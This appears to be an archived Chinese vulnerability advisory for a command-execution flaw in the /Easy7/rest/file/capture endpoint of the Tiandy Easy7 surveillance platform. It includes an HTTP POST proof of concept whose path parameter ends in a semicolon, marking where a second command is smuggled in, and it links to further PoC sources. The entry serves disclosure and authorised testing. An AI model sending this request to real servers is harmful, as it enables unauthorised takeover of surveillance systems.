---
title: 天地伟业Easy7 /Easy7/rest/file/capture 命令执行漏洞
cve: ''
severity: 严重
type: 命令执行
vendor: 天地伟业
product: 天地伟业Easy7
published: '2026-04-30'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/DDS95vtt2bqF0IB_6-8DHJtoxB8OCQsdXnh6VJvs51-NJre9FN-yDsnbFuk0O_RHhE--YnRiebJE_M8jp1nUxQtjcwJz04ymoR4Nl1MAhUQBmCbJVg
references:
- https://mrxn.net/jswz/easy7-rest-file-capture-rce.html
- https://www.ddpoc.com/DVB-2024-6710.html
- https://github.com/Mr-xn/Penetration_Testing_POC/blob/master/README.md
- https://mrxn.net/tag/%E6%BC%8F%E6%B4%9E
- https://feed.craftedsignal.io/briefs/2026-05-tiandy-command-injection/
- https://stack.watch/vuln/CVE-2026-7698/
---

# 天地伟业Easy7 /Easy7/rest/file/capture 命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DDS95vtt2bqF0IB_6-8DHJtoxB8OCQsdXnh6VJvs51-NJre9FN-yDsnbFuk0O_RHhE--YnRiebJE_M8jp1nUxQtjcwJz04ymoR4Nl1MAhUQBmCbJVg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：命令执行
- **影响产品**：天地伟业Easy7
- **收录日期**：2026-04-30
- **PoC 状态**：Public

## 描述

天地伟业Easy7是天地伟业技术有限公司推出的智能视频监控管理平台,广泛应用于安防监控、智慧城市、交通管理等领域,提供视频预览、录像回放、设备管理等功能。该系统采用J2EE架构,提供Web化管理界面,支持多用户并发访问和分布式部署。天地伟业Easy7 /Easy7/rest/file/capture 接口存在命令执行漏洞,攻击者可通过构造恶意参数执行任意系统命令,获取服务器权限,造成严重安全风险。

## PoC

```http
POST /Easy7/rest/file/capture HTTP/1.1
Host: 
Accept-Encoding: gzip
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:149.0) Gecko/20100101 Firefox/149.0
Content-Type: application/x-www-form-urlencoded
Content-Length: 24

srsPathId=1&path=1.mp4;
```

独立文件：[`pocs/2026/2026_天地伟业easy7-easy7-rest-file-capture-命令执行漏洞.http`](../../pocs/2026/2026_天地伟业easy7-easy7-rest-file-capture-命令执行漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://mrxn.net/jswz/easy7-rest-file-capture-rce.html
- https://www.ddpoc.com/DVB-2024-6710.html
- https://github.com/Mr-xn/Penetration_Testing_POC/blob/master/README.md
- https://mrxn.net/tag/%E6%BC%8F%E6%B4%9E
- https://feed.craftedsignal.io/briefs/2026-05-tiandy-command-injection/
- https://stack.watch/vuln/CVE-2026-7698/
